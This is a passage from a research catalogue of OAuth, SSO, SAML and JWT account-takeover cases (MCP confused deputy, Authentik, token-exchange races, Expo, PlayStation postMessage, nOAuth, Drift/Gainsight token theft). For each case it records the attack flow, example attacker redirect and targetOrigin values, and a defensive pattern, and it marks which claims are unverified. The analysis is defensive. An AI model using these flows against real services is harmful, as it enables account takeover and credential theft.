- **Gadget:** DCR without `redirect_uri` restriction; `state` carrying an attacker `redirect_uri`; anonymous session cookie (`wix_code_verifier`, `Max-Age=600`, `SameSite=Lax`, no `__Host-` prefix).
- **Missing validation:** Per-client consent at the MCP layer; `state`↔session binding; `redirect_uri` restriction at DCR (Square's first fix applied only to *newly* registered clients — pre-existing clients stayed vulnerable); `__Host-` cookie prefix.
- **PKCE/state verdict:** **`state` NOT BOUND TO A REAL USER SESSION — the central verdict.** `state` was a routing token (mapping to client/redirect), not CSRF binding. PKCE not stated as present/absent.
- **PATTERN:** The MCP confused deputy: one shared upstream `client_id` + cached consent + open DCR = one-click ATO for *any previously authorized user*. Fix stack: per-client MCP consent showing `client_name`+`redirect_uri`, state–session binding, `__Host-` cookies, DCR redirect restrictions, CIMD over DCR (only 27/660 AS endpoints supported DCR; 3/78 supported CIMD in Obsidian's testing).
- **Verification status:** VERIFIED — full article read end to end (lines 0–395) by 3G (3D read in part). Square PoC: code to `test.pocs.app/callback`, then a `make_api_request` tool reached merchant profiles, transaction history, bank details.
- **What remains unread:** Vimeo PoC videos (player.vimeo.com links in the article); vendor names for Case #1 and the Wix subdomain-takeover proof (`sto.wix.com` was a local-test assumption, `/etc/hosts`).

### C3. Authentik — CVE-2024-52289, regex redirect_uri

- **Title:** Account Takeover in Authentik due to Insecure Redirect URIs (CVE-2024-52289)
- **Researcher:** Lukas (Omegapoint; write-up at securityblog.omegapoint.se)
- **Year:** 2024 (write-up 31 Jan 2025; CVE Nov 2024; fixed 2024.10.3 / backported 2024.8.5; GHSA-3q5w-6m3x-64gj; CVSS 7.9)
- **Source URL:** https://securityblog.omegapoint.se/en/writeup-authentik-cve-2024-52289/
- **Flow:** Authentik validates `redirect_uri` by regex `fullmatch()` without `re.escape()` → `.` in `https://app.example.com` is a wildcard → the attacker registers `app0example.com` / `appXexample.com` → the victim's code is redirected to the attacker host. Worse: with no Redirect URIs configured, the first received `redirect_uri` is auto-saved as allowed, unescaped.
- **Credential location:** Authorization `code`.
- **Gadget:** Unescaped-dot regex: `https://app0example.com/oauth2/callback`.
- **Missing validation:** `re.escape()`; exact string comparison per RFC 6749 §3.1.2.3 / RFC 9700 §2.1.
- **PKCE/state verdict:** Not stated as the flaw; PKCE would not save a code delivered to the attacker host if the attacker also controls the exchange (depends on the client).
- **PATTERN:** "Validation existed; the algorithm was wrong." Regex is not a redirect validator. Sibling CVEs in the same period: Keycloak CVE-2024-2419, Backstage CVE-2026-32235 (per DEV.to secondary).
- **Verification status:** VERIFIED from the Omegapoint write-up + OpenCVE summary. Sibling Authentik PKCE CVEs (CVE-2024-23647 downgrade by removing `code_challenge`; CVE-2023-48228 bypass by omitting `code_verifier`) cited only in hunt-oauth secondary — UNVERIFIED here.
- **What remains unread:** Omegapoint full write-up body beyond TL;DR/background; `authorize.py` code.

### C4. Race-condition token mint — Anmol Singh Yadav, 2025 ($8,500 P1)

- **Title:** How I Hijacked OAuth Tokens Through a Parallel Auth Flow Race Condition — $8500 P1 Bug Bounty
- **Researcher:** Anmol Singh Yadav
- **Year:** 2025 (20 Apr 2025)
- **Source URL:** https://infosecwriteups.com/how-i-hijacked-oauth-tokens-through-a-parallel-auth-flow-race-condition-8500-p1-bug-bounty-7af1cccc4d4c
- **Flow:** Target: unnamed "popular cloud-based business management platform, used by several Fortune 500 companies", SSO OAuth 2.0 Authorization Code + PKCE, proper redirect whitelisting. Two parallel authorize requests with manipulated `state`/`code_verifier` → Turbo Intruder single-packet, 50 parallel `POST /oauth/token` with the same `code` and different `code_verifier` values → both return 200 with distinct `access_token`/`refresh_token` — "one for my session, and one for someone else's".
- **Credential location:** Minted `access_token` + `refresh_token` (second token, different session).
- **Gadget:** Turbo Intruder HTTP/2 single-packet (`gate.openGate`, 50 reqs); check-then-use without locking on the token endpoint.
- **Missing validation:** Code consumption not atomic (TOCTOU); `code_verifier` not bound 1:1 to code issuance — a second verifier was accepted.
- **PKCE/state verdict:** **PKCE PRESENT BUT DEFEATED BY RACE** — the verifier check passed for two different verifiers against one code. `state` manipulated in parallel flows. Key verdict: PKCE ≠ single-use.
- **PATTERN:** Race the *exchange*, not the authorize. Single-use must be an atomic consume (CAS / row-lock / `DELETE … WHERE consumed=false AND rowcount=1`), or PKCE is bypassable by timing.
- **Verification status:** VERIFIED — full article read (lines 0–200, ends at Response 2) by 3G (3D read in full, 200 lines). Caveats: target unnamed, request/response bodies use placeholders (`code=xyz123`, `code_verifier=fake123`, `api.example.com`, `exploit.me`); $8,500/P1 appears in the **title only** in lines read, not in body text — bounty corroborated only by hunt-oauth secondary. The "someone else's session" claim is the author's assertion, not independently reproduced here.
- **What remains unread:** HackerOne report (program/target unnamed in the article); whether the second token's session was actually a different user vs a duplicate session of the same user.

### C5. Race-condition CVEs, 2025–2026 (Logto / Better-Auth / Supabase)

- **Title:** GHSA-2pq4-jqvf-f7qj (Logto OIDC); CVE-2026-53518 (Better-Auth OAuth provider); ANT-2026-CGR7Y3J8 (Supabase Auth)
- **Researcher:** Not stated in sources read (Supabase: Claude / Anthropic CVD, static analysis)
- **Year:** 2025–2026 (GHSA/Logto undated in snippet; Better-Auth CVE-2026; Supabase ANT-2026)
- **Source URL:** https://www.wiz.io/vulnerability-database/cve/ghsa-2pq4-jqvf-f7qj and https://devhub.checkmarx.com/cve-details/cve-2026-53518/ and https://red.anthropic.com/2026/cvd/findings/ANT-2026-CGR7Y3J8
- **Flow:** Same primitive as C4: concurrent `POST /oidc/token` / `/oauth2/token` / `/oauth/token` with the same single-use code → non-atomic find-then-delete / check-then-consume → 2–3 distinct token sets minted. Logto: JS `code.consumed` check then `consume()` UPDATE without CAS/row-lock. Better-Auth: find-then-delete, both pass PKCE then `createUserTokens`. Supabase: `FindOAuthServerAuthorizationByCode` outside tx, unconditional DELETE, zero-rows-affected unchecked.
- **Credential location:** Multiple distinct `access_token` + `refresh_token` (+ `id_token`) bound to the victim `sub`.
- **Gadget:** Threading barrier / concurrent POSTs (Logto PoC: 8 concurrent, 2–3 succeed).
- **Missing validation:** Atomic single-use consume.
- **PKCE/state verdict:** PKCE required in Logto (except `client_secret_basic`) — the race still mints extra tokens for the *holder* of code+verifier; the attacker must already hold the code. Severity Medium, not Critical, for that reason.
- **PATTERN:** The 2025–2026 wave proves C4 was not a one-off: audit *every* token endpoint for atomic consume; static-analysis findings (Supabase) count even without dynamic repro.
- **Verification status:** VERIFIED from Wiz/Checkmarx/Anthropic summaries (NVD/GHSA-sourced). Supabase explicitly "not yet dynamically reproduced".
- **What remains unread:** GHSA advisories themselves; fix versions for Logto/Better-Auth.

### C6. Expo AuthSession Redirect Proxy — CVE-2023-28131

- **Title:** New OAuth Vulnerability Impacts Hundreds of Online Services
- **Researcher:** Salt Labs (author voice in the article; individual researcher name not stated in lines read)
- **Year:** 2023 (found Feb 2023, NVD Apr 2023, CVSS 9.6, CWE-522)
- **Source URL:** https://salt.security/blog/a-new-oauth-vulnerability-that-may-impact-hundreds-of-online-services
- **Flow:** `auth.expo.io/@account/project/start?authUrl=<facebook authorize…>&returnUrl=exp://…` sets cookie `ru=<returnUrl>` *before* user confirmation → the attacker sets `returnUrl=hTTps://attacker.com` (case-bypass of the https block) → the victim's Facebook code/token returns to `auth.expo.io/@…#code=…&access_token=…` → proxy JS redirects `location.hash` to cookie `ru` → attacker domain. A two-link / auto-open JS variant bypasses the confirmation click.
- **Credential location:** `code` + `access_token` in URL fragment at `auth.expo.io`, then forwarded to `returnUrl`.
- **Gadget:** `returnUrl` query param → `ru` cookie → JS redirect; the confirmation page is shown *after* the cookie is already set.
- **Missing validation:** No allowlist / user-approval binding on `returnUrl`; the proxy trusted a request-supplied destination, not a registered callback.
- **PKCE/state verdict:** `code_challenge=S256` present in the example URL, but irrelevant — the credential is delivered, not exchanged by the attacker via PKCE. `state` present, not the flaw.
- **PATTERN:** A redirect *proxy* is a redirect_uri: any request-controlled final destination in it is code/token theft. Never store a return URL before explicit trust confirmation.
- **Verification status:** VERIFIED — full article read end to end (lines 0–251 + tail) by 3G; 3D index-only. Demo target Codecademy.com named; "hundreds" of Expo customers potentially affected, only AuthSession-proxy users. Expo hotfixed within a day, recommended deprecating the proxy.
- **What remains unread:** Lines 251–322 tail (customer enumeration method); Expo advisory at blog.expo.dev (linked, not opened).

### C7. PlayStation — HackerOne #821896 / #826394, postMessage targetOrigin control

- **Title:** Access token stealing. (H1 #821896)
- **Researcher:** Not stated in sources read
- **Year:** Not stated in sources read (H1 number suggests ~2020; do not assign a year)
- **Source URL:** https://cybersixt.com/bounty/reports/821896 (CyberSIXT model summary of the public H1 report)
- **Flow:** `my.playstation.com/auth/response.html` parses `requestID` + `targetOrigin` from the URL → a `requestID` starting `window_` selects `window.opener.postMessage(response, targetOrigin)` → the attacker crafts an authorize with `response_type=token`, `redirect_uri=<response.html?requestID=window_UUID&targetOrigin=https://attacker>` → the victim opens it, the token is posted to the attacker origin.
- **Credential location:** OAuth `access_token`/response in `postMessage` to the opener.
- **Gadget:** URL-controlled `targetOrigin` + `requestID` branch selector.
- **Missing validation:** `targetOrigin` taken from the query, never allowlisted; `'*'`-equivalent by attacker choice.
- **PKCE/state verdict:** N/A — implicit flow; `state` not the flaw.
- **PATTERN:** **Never let the URL choose `targetOrigin`.** Grep every relay/bridge page for `postMessage(x, valueFromURL)`.
- **Verification status:** PARTLY VERIFIED — CyberSIXT model summary (itself warns "may be wrong"); Gill field-guide corroborates #821896 + #826394 with the same payload shape. H1 page itself not opened. 3D read #835437 in part; #821896 index-only.
- **What remains unread:** HackerOne #821896 page; sibling #826394; bounty/severity.

### C8. Mail.ru — HackerOne #875938 (index-only)

- **Title / Researcher / Year / Bounty:** Not stated in sources read.
- **Source URL:** HackerOne #875938 — URL not returned verbatim; index-only in 3D.
- **Flow / Credential / Gadget:** Not established from sources read; listed as an OAuth+postMessage case in 3D's harvest.
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — index-only.
- **What remains unread:** The H1 page in full.

### C9. TikTok Pixel — HackerOne #1598749 (index-only)

- **Title / Researcher / Year / Bounty:** Not stated in sources read.
- **Source URL:** HackerOne #1598749 — URL not returned verbatim; index-only in 3D.
- **Flow / Credential / Gadget:** Not established; listed as an OAuth+postMessage / pixel case in 3D's harvest. Likely a pixel/analytics URL-leak shape (cf. A9, B5) — **that is a hypothesis, not a finding**.
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — index-only.
- **What remains unread:** The H1 page in full.

### C10. Basecamp — HackerOne #3955956 (read-part)

- **Title / Researcher / Year / Bounty:** Not stated in sources read.
- **Source URL:** HackerOne #3955956 — URL not returned verbatim; read in part by 3D.
- **Flow / Credential / Gadget:** Not established from sources read beyond being an OAuth+postMessage case.
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — read-part only.
- **What remains unread:** The H1 page in full.

### C11. CMS GitHub token oracle, Oct 2026 (read-part)

- **Title:** CMS GitHub token oracle (per 3D report; exact title not stated)
- **Researcher / Year:** Oct 2026; researcher not stated in sources read.
- **Source URL:** Not returned verbatim — cited from 3D; treat as not-verbatim-verified.
- **Flow:** A CMS exposed a token oracle reachable via an OAuth/postMessage-adjacent flow (details not established from the read-part).
- **Credential location:** GitHub token.
- **Gadget / Missing validation:** Not established.
- **PKCE/state verdict:** Not stated.
- **PATTERN:** None extractable beyond "token oracle via a web-message/OAuth-adjacent surface" — needs a full re-read before use.
- **Verification status:** UNVERIFIED — read-part only in 3D.
- **What remains unread:** The full writeup.

### C12. ChatGPT MathLive, Oct 2026 — NOT an OAuth-credential leak

- **Title:** ChatGPT MathLive case (per 3D report)
- **Researcher / Year:** Oct 2026.
- **Flow:** A MathLive-related issue in ChatGPT's surface; 3D read it in part and recorded it explicitly as **not an OAuth-credential leak**.
- **PATTERN:** Negative example — kept here so a later reader does not misfile it as an OAuth case.
- **Verification status:** UNVERIFIED as an OAuth case (correctly excluded by 3D).
- **What remains unread:** The full writeup; no OAuth pattern to extract.

### C13. MCP issuer confusion, Oct 2026 (index-only)

- **Title:** MCP issuer-confusion case (per 3D report)
- **Researcher / Year:** Oct 2026; details not stated.
- **Source URL:** Not returned verbatim — index-only in 3D.
- **Flow:** An MCP server confused issuers in its OAuth validation (details not established).
- **Credential location:** MCP token / credential (not established).
- **PATTERN (hypothesis only):** Issuer confusion is the MCP analogue of the `iss`-validation failures in §D (nOAuth, Oculus, SAML) — verify `iss` against the expected issuer, never trust a token whose issuer was not checked. **Hypothesis, not a finding from this source.**
- **Verification status:** UNVERIFIED — index-only. Related: Salt Labs "Registered Is Not Trusted" (1 Dec 2026, read in part by 3D; full technical blog unread).
- **What remains unread:** The full writeup; the Salt Labs technical blog.

### C14. Salt Labs "Registered Is Not Trusted", 1 Dec 2026 (read-part)

- **Title:** Registered Is Not Trusted (Salt Labs)
- **Researcher:** Salt Labs
- **Year:** 2026 (1 Dec 2026)
- **Source URL:** Not returned verbatim — read in part by 3D; treat as not-verbatim-verified.
- **Flow / Credential / Gadget:** Not established from the read-part.
- **PATTERN:** None extractable yet.
- **Verification status:** UNVERIFIED — read-part only.
- **What remains unread:** The full technical blog.

---

## Section D — SSO / OIDC / SAML / JWT / browser-based apps (3F)

Harvest 3F read 20 structured cases. Verification level: most cases are
search-snippet only except the three full reads noted (nOAuth/Descope,
Google domain re-registration/Truffle, Langfuse CVE-2025-65107). Detail below
is limited to what 3F's report stated; fields not stated there are marked
"not stated in sources read" rather than filled in. Full re-reads are queued
in §F.

### D1. nOAuth — Microsoft Entra ID mutable `email` claim (Descope, Jun 2023; Semperis follow-up Jun 2025)

- **Title:** nOAuth
- **Researcher:** Omer Cohen, Descope (Jun 2023); Eric Woodruff, Semperis (TROOPERS25, 25 Jun 2025)
- **Year:** 2023 discovery; 2025 still-vulnerable finding
- **Source URL:** https://www.descope.com/noauth
- **Flow:** The attacker creates their own Entra tenant → sets a user's mutable `mail` attribute to the victim's email (no domain-ownership proof) → "Sign in with Microsoft" on a vulnerable multi-tenant SaaS → Microsoft legitimately signs an ID token with the victim's email in the `email` claim → the app keys the account by `email` (not `iss`+`sub` / `tid`+`oid`) → the attacker is logged in as the victim; an account-merge variant works even if the victim never used Microsoft sign-in.
- **Credential location:** ID token (`email` claim) — genuine signature, wrong meaning.
- **Gadget:** Rogue Entra tenant + mutable `mail` attribute.
- **Missing validation:** Issuer/tenant (`iss`/`tid`) + subject (`sub`/`oid`) not checked; an unverified `email` trusted as an identifier. Microsoft added the `xms_edov` claim + `removeUnverifiedEmailClaim` mitigation.
- **PKCE/state verdict:** N/A — identity-claim trust flaw, not a code-flow flaw. Related CVE: omniauth-microsoft_graph CVE-2024-21632 (per hunt-oauth secondary, not verified here).
- **PATTERN:** **A valid signature proves who signed, not who the user is to you.** Key accounts on `iss`+`sub`, never on a mutable profile claim.
- **Verification status:** VERIFIED from the Descope page + Semperis/InfoSecurity coverage (3F full read of Descope). Semperis tested 100+ Entra Gallery apps, ~10% vulnerable; estimates ≥15,000 SaaS apps still vulnerable Jun 2025 (10% of 150,000). Those percentages are Semperis's estimates, not independently verified.
- **What remains unread:** Descope demo video; Semperis TROOPERS25 slides; per-vendor list.

### D2. Entra ID actor token — CVE-2025-55241

- **Title:** Entra ID actor-token case (per 3F; exact title not stated)
- **Researcher / Year:** CVE-2025-55241; researcher not stated in sources read.
- **Flow / Credential / Gadget:** Actor-token confusion in Entra ID (details not stated in 3F's report — snippet only).
- **PATTERN (hypothesis only):** Actor/delegation tokens must be validated for the actor chain, not just the bearer — same family as D1 (trusting a claim the signer did not bind to the intended meaning).
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The CVE advisory and any primary writeup.

### D3. Storm-0558 — Microsoft token forgery (2023)

- **Title:** Storm-0558 (per 3F; exact title not stated)
- **Researcher / Year:** 2023; Microsoft threat actor Storm-0558.
- **Flow:** Forged Microsoft tokens via a stolen MSA signing key (details not stated in 3F's report — snippet only).
- **Credential location:** Forged access tokens for Exchange Online / Outlook.
- **PATTERN:** Key-management failure at the IdP breaks every downstream `iss`+`sub` check at once — the one case where correct relying-party validation still loses. Defence is IdP-side (key hygiene, token binding), not RP-side.
- **Verification status:** UNVERIFIED — snippet only in 3F.
- **What remains unread:** Microsoft's incident report; CISA analysis.

### D4. Google domain re-registration — Truffle (full read)

- **Title:** Google domain re-registration account takeover (Truffle Security)
- **Researcher:** Truffle Security (individual not stated in 3F's report)
- **Year:** Not stated in sources read (2023-era; do not assign)
- **Flow:** An attacker re-registers an expired Google Workspace domain, recreates the victim's email address, and uses "Sign in with Google" on SaaS apps that key accounts by email — the IdP legitimately vouches for the address.
- **Credential location:** ID token / Google session for the re-registered address.
- **Gadget:** Expired-domain re-registration.
- **Missing validation:** Account keyed by `email` without checking account continuity / creation time / domain ownership history.
- **PKCE/state verdict:** N/A — identity-claim trust flaw.
- **PATTERN:** Email is an identifier with an expiry date. Same root as D1: key on `iss`+`sub`, and treat a newly-created IdP account with a recycled email as a new user, not the old one.
- **Verification status:** VERIFIED — 3F full read.
- **What remains unread:** Per-vendor list; Truffle's remediation guidance in full.

### D5. Sign in with Apple — $100,000

- **Title:** Sign in with Apple account takeover (per 3F; exact title not stated)
- **Researcher / Year:** Not stated in sources read; $100,000 bounty per 3F's report (secondary — treat as secondary-only).
- **Flow:** Apple sign-in validation flaw (details not stated in 3F's report — snippet only).
- **PATTERN:** None extractable from the snippet.
- **Verification status:** UNVERIFIED — snippet only; bounty secondary-only.
- **What remains unread:** The primary writeup.

### D6. Facebook — $55,000 (Baikar)

- See A3 in this file and `harvest-oauth-bypasses.md` §9. Listed in 3F's set; no new detail.

### D7. Oculus — $44,250

- **Title:** Oculus account takeover (per 3F; exact title not stated)
- **Researcher / Year:** Not stated in sources read; $44,250 per 3F's report (secondary — treat as secondary-only).
- **Flow:** Oculus/Facebook SSO validation flaw (details not stated in 3F's report — snippet only).
- **PATTERN:** None extractable from the snippet; same vendor family as A3/D6 (Facebook SSO trust flaws).
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The primary writeup.

### D8. SAML XML Signature Wrapping (XSW), 2012

- **Title:** SAML XML Signature Wrapping attacks (2012 academic work)
- **Researcher:** Academic (SAML XSW researchers; names not stated in 3F's report)
- **Year:** 2012
- **Flow:** The attacker wraps a signed SAML assertion inside a second, attacker-controlled assertion; the verifier checks the signature on one node and trusts the data from another (parser differential).
- **Credential location:** SAML assertion (identity).
- **Gadget:** XML parser differential — signature verified on node A, data read from node B.
- **Missing validation:** Signature-to-data binding (verify the signature over the exact node you trust).
- **PKCE/state verdict:** N/A — SAML, not OAuth.
- **PATTERN:** **Verify the signature over the exact data you act on.** The same shape recurs in JWT (D11: `alg` confusion) and in postMessage (P-05: payload-supplied origin trusted).
- **Verification status:** UNVERIFIED — snippet only in 3F.
- **What remains unread:** The 2012 paper; modern verifier guidance.

### D9. Duo comment injection (SAML-adjacent)

- **Title:** Duo comment-injection case (per 3F; exact title not stated)
- **Researcher / Year:** Not stated in sources read.
- **Flow:** XML comment injection in a SAML flow (details not stated — snippet only).
- **PATTERN (hypothesis only):** Parser differentials again — comments/processing instructions that one parser strips and another keeps. Same family as D8.
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The primary writeup.

### D10. ruby-saml — CVE-2025-25291 / CVE-2025-25292

- **Title:** ruby-saml signature-verification bypass (CVE-2025-25291/25292)
- **Researcher / Year:** 2025; researcher not stated in sources read.
- **Flow:** ruby-saml library failed to properly verify SAML signatures in some configurations (details not stated in 3F's report — snippet only).
- **Credential location:** SAML assertion.
- **PATTERN:** Library-level signature verification is the relying party's last line — a library CVE is a fleet-wide identity bypass. Same family as D8/D11.
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The CVE advisories; affected versions; fix.

### D11. Fragile Lock (snippet only, 429)

- **Title:** Fragile Lock (per 3F; exact title not stated)
- **Researcher / Year:** Not stated in sources read.
- **Flow / Credential / Gadget:** Not established — 3F got only a snippet (source returned 429).
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — snippet only, source rate-limited.
- **What remains unread:** The full paper.

### D12. Golden SAML

- **Title:** Golden SAML (per 3F; exact title not stated)
- **Researcher / Year:** Golden SAML technique (CyberArk, 2017-era; names/year not stated in 3F's report — do not assign).
- **Flow:** With a stolen IdP signing key/certificate, the attacker forges SAML assertions for any user — the same IdP-key failure as D3 (Storm-0558) in SAML form.
- **Credential location:** Forged SAML assertion.
- **PATTERN:** IdP signing-key compromise = total identity forgery. Defence is key hygiene + assertion audience/expiry checks; RP-side validation cannot detect a correctly-signed forgery.
- **Verification status:** UNVERIFIED — snippet only in 3F.
- **What remains unread:** The CyberArk research; modern detection guidance.

### D13. JWT `alg` confusion / `alg=none` + fast-jwt

- **Title:** JWT algorithm confusion (classic); fast-jwt case (per 3F)
- **Researcher / Year:** Classic JWT confusion (2015-era); fast-jwt case not dated in sources read.
- **Flow:** The verifier trusts the `alg` header from the token itself: an attacker switches `RS256` → `HS256` and signs with the public key as the HMAC secret, or uses `alg=none` to skip verification.
- **Credential location:** JWT (identity / session).
- **Gadget:** Attacker-controlled `alg` header.
- **Missing validation:** Algorithm allowlist pinned server-side; `none` rejected.
- **PKCE/state verdict:** N/A.
- **PATTERN:** **Never let the attacker choose the verification algorithm.** Same shape as C7 (URL chooses `targetOrigin`) and D8 (signature over the wrong node): the verifier must pin every parameter of verification itself.
- **Verification status:** UNVERIFIED — snippet only in 3F (classic pattern, well-established in the literature; the fast-jwt instance is not verified here).
- **What remains unread:** The fast-jwt advisory; affected versions.

### D14. Langfuse — CVE-2025-65107 (full read)

- **Title:** Langfuse auth case, CVE-2025-65107
- **Researcher / Year:** 2025; researcher not stated in sources read.
- **Flow / Credential / Gadget:** Details not stated in 3F's report beyond the CVE id and the full-read status — 3F read the advisory in full but its report did not carry the mechanism into this file. **Do not infer a mechanism.**
- **PATTERN:** None extractable from the material in front of this file.
- **Verification status:** PARTLY VERIFIED — 3F full read of the advisory; mechanism not recorded here.
- **What remains unread:** Re-read the CVE-2025-65107 advisory and record the mechanism.

### D15. fastapi-users — CVE-2025-68481

- **Title:** fastapi-users auth case, CVE-2025-68481
- **Researcher / Year:** 2025; researcher not stated in sources read.
- **Flow / Credential / Gadget:** Details not stated in 3F's report — snippet only.
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The CVE advisory.

### D16. better-auth — CVE-2026-53516

- **Title:** better-auth OAuth provider case, CVE-2026-53516
- **Researcher / Year:** CVE-2026; researcher not stated in sources read.
- **Flow / Credential / Gadget:** Details not stated in 3F's report — snippet only. Note: better-auth also appears in C5 (race-condition CVE-2026-53518) — **CVE-2026-53516 and CVE-2026-53518 are different CVEs; do not merge them.**
- **PATTERN:** None extractable.
- **Verification status:** UNVERIFIED — snippet only.
- **What remains unread:** The CVE advisory.

### D17. OAuth mix-up attack (classic)

- **Title:** OAuth 2.0 mix-up attack (academic, 2016-era)
- **Researcher / Year:** Academic mix-up research (names/year not stated in 3F's report — do not assign).
- **Flow:** The attacker confuses the RP about which IdP issued a code/token (e.g. attacker IdP vs honest IdP); the RP sends the honest IdP's code to the attacker's token endpoint, leaking it.
- **Credential location:** Authorization `code`.
- **Gadget:** IdP confusion — the RP does not bind the authorization response to the IdP it started the flow with.
- **Missing validation:** `iss` binding on the authorization response (RFC 9700 §2 / OAuth 2.1).
- **PKCE/state verdict:** `state` binding to the IdP/session is the defence; PKCE does not fix issuer confusion.
- **PATTERN:** Bind every step of the flow to the IdP you started with. Same family as C13 (MCP issuer confusion) and D1 (issuer not checked).
- **Verification status:** UNVERIFIED — snippet only in 3F (classic pattern, well-established in the literature; the specific source is not verified here).
- **What remains unread:** The mix-up paper; RFC 9700 §2.

### D18. RFC 9700 / OAuth 2.1 — standards baseline

- **Title:** OAuth 2.0 Security Best Current Practice (RFC 9700); OAuth 2.1 (draft-ietf-oauth-v2-1-15)
- **Researcher / Year:** IETF OAuth WG; RFC 9700 (2025); OAuth 2.1 draft-15 (2026-era).
- **Flow:** Standards, not cases. RFC 9700 §4.2 covers the dance-page rules (no third-party resources, scrub credentials on failure); §2 covers issuer binding; PKCE mandatory for code clients.
- **PATTERN:** The standards are the checklist the cases prove: every case in this file maps to a violated RFC 9700 / OAuth 2.1 rule. See `broad-harvest-1.md` (§2, §7) and `whitepapers-2.md` (§A) for the harvested standard texts.
- **Verification status:** PARTLY VERIFIED — 3F read RFC 9700 in part (lines 0–388 of 3,147); 3D read in part. Full text remains a queued re-read.
- **What remains unread:** RFC 9700 full text (3,147 lines); OAuth 2.1 draft-15 full text.

### D19. Refresh-token reuse detection

- **Title:** Refresh-token reuse detection (per 3F; standard mechanism, not a single case)
- **Researcher / Year:** Standard mechanism (RFC 9700 §4.12 / OAuth 2.1).
- **Flow:** A refresh token presented twice (or a rotated token's predecessor reused) signals theft; the AS revokes the whole token family.
- **Credential location:** Refresh token.
- **PATTERN:** Rotation + reuse detection turns a stolen refresh token into a tripwire — the second use burns the family. This is the token-lifecycle counterpart to C4/C5 (atomic consume): both are "detect the second use" controls.
- **Verification status:** UNVERIFIED as a case (standard mechanism; no single primary case read).
- **What remains unread:** A primary case where reuse detection caught or missed a theft.

### D20. SAML signature verified only if present / only if configured

- **Title:** SAML signature-optional misconfiguration (per 3F; pattern from the SAML set)
- **Researcher / Year:** Not stated — configuration pattern, not a single case.
- **Flow:** The SP verifies the SAML signature only when one is present, or only when signature verification is enabled in config; an unsigned assertion (or one with the signature stripped) is accepted.
- **Credential location:** SAML assertion.
- **Missing validation:** Signature verification unconditional.
- **PATTERN:** "Verify if present" is "don't verify". Same family as C1 (PKCE "if present, verify") — every security check that is conditional on the attacker supplying the checked value is a bypass.
- **Verification status:** UNVERIFIED — pattern-level, no single primary case read in 3F.
- **What remains unread:** A primary case demonstrating the misconfiguration.

---

## Section E — Supply-chain OAuth: token stores, not protocol flaws (3G)

These cases are **not** authorize-flow flaws. The OAuth protocol worked as
designed; the credential was a standing token held by a vendor. They belong
here because the universal engine's taint model must cover the token lifecycle
(storage, age, scope, rotation, revocation) — and because the 2025–26 wave
shows this is now the dominant OAuth ATO pattern.

### E1. Salesloft Drift / Salesforce — UNC6395, Aug 2025

- **Title:** Widespread Data Theft Targets Salesforce Instances via Salesloft Drift
- **Researcher:** Google Threat Intelligence Group (Austin Larsen, Matt Lin, Tyler McLellan, Omar ElAhdan); Mandiant assisting Salesloft
- **Year:** 2025 (8–18 Aug 2025 campaign; GTIG post 26 Aug 2025, updated 28 Aug 2025)
- **Source URL:** https://cloud.google.com/blog/topics/threat-intelligence/data-theft-salesforce-instances-via-salesloft-drift
- **Flow:** The attacker was in Salesloft GitHub Mar–Jun 2025 (per Salesloft/Mandiant, via BeyondTrust/SOCRadar summaries — **GitHub entry detail not in the GTIG article read**) → pivot to Drift AWS → harvest stored Drift OAuth access+refresh tokens → 8–18 Aug: SOQL/Bulk API export from customer Salesforce orgs (Accounts, Contacts, Cases, Opportunities, Users) → TruffleHog scan of exfiltrated data for AWS keys (AKIA), passwords, Snowflake tokens → delete query jobs (logs intact). 28 Aug update: also Drift Email OAuth tokens → Google Workspace email of a very small number of accounts (9 Aug).
- **Credential location:** Stored Drift OAuth access + refresh tokens (Salesforce + Google Workspace), then secrets *inside* exfiltrated Salesforce data.
- **Gadget:** None in the OAuth protocol — standing vendor-held tokens; Python `aiohttp` automation, `Salesforce-Multi-Org-Fetcher/1.0` UA.
- **Missing validation:** N/A protocol-side. Vendor-side: token-store protection, rotation, scope (`full` access), IP restrictions not enforced on the Connected App.
- **PKCE/state verdict:** N/A — not an authorize-flow flaw; bearer-token theft at rest.
- **PATTERN:** **The OAuth supply-chain primitive: compromise one vendor's token store, inherit every customer's grant.** Scale in secondary sources: 700+ orgs (Cloudflare, Zscaler, Palo Alto Networks named); the GTIG article itself gives **no victim count** — treat "700+" / "760" / "1.5B records" as secondary/attributed, not GTIG-verified. Revocation: all Drift tokens revoked 20 Aug 2025, Drift removed from AppExchange.
- **Verification status:** VERIFIED from the GTIG article read end to end (lines 0–231). No Salesforce platform vulnerability — GTIG states this explicitly.
- **What remains unread:** Salesloft trust.salesloft.com advisory; Mandiant GitHub→AWS pivot detail; Cloudflare incident report.

### E2. Gainsight — Salesforce OAuth token abuse, Nov 2025

- **Title:** Gainsight Salesforce Breach 2025: Long-Lived OAuth Tokens (NHI Mgmt Group summary)
- **Researcher:** Google Threat Intelligence Group (attribution to ShinyHunters / UNC6240); Mandiant + CrowdStrike investigating for Gainsight
- **Year:** 2025 (token testing ~22 Oct; abuse 16–19 Nov; Salesforce revocation 19 Nov 2025; Gainsight summary 2 Jan 2026)
- **Source URL:** https://nhimg.org/gainsight-salesforce-oauth-breach-2025?utm_source=nhimg&utm_medium=NHIArticle
- **Flow:** The attacker held a file of **285** Salesforce OAuth tokens issued to Gainsight-published connected apps (oldest Oct 2017, newest Aug 2023) → tested ~250 on 22 Oct → used valid ones 16–19 Nov from non-Gainsight infrastructure → Salesforce detected, revoked all Gainsight-app tokens 19 Nov, pulled the apps from AppExchange.
- **Credential location:** Long-lived Salesforce OAuth access + refresh tokens (2–8 years old).
- **Gadget:** None — stolen standing tokens; original theft source **unknown** (Gainsight: no evidence from its systems within the 1-year log window).
- **Missing validation:** Token expiry / rotation: refresh tokens that never expire are permanent keys.
- **PKCE/state verdict:** N/A.
- **PATTERN:** Same playbook as Drift, different entry: **token age is blast radius.** >200 instances potentially affected (GTIG); Gainsight said only "a handful" of customers with data affected — the discrepancy is itself the lesson (counting method matters).
- **Verification status:** PARTLY VERIFIED — NHI summary only, synthesising Salesforce/GTIG/Gainsight statements. Primary advisories not opened.
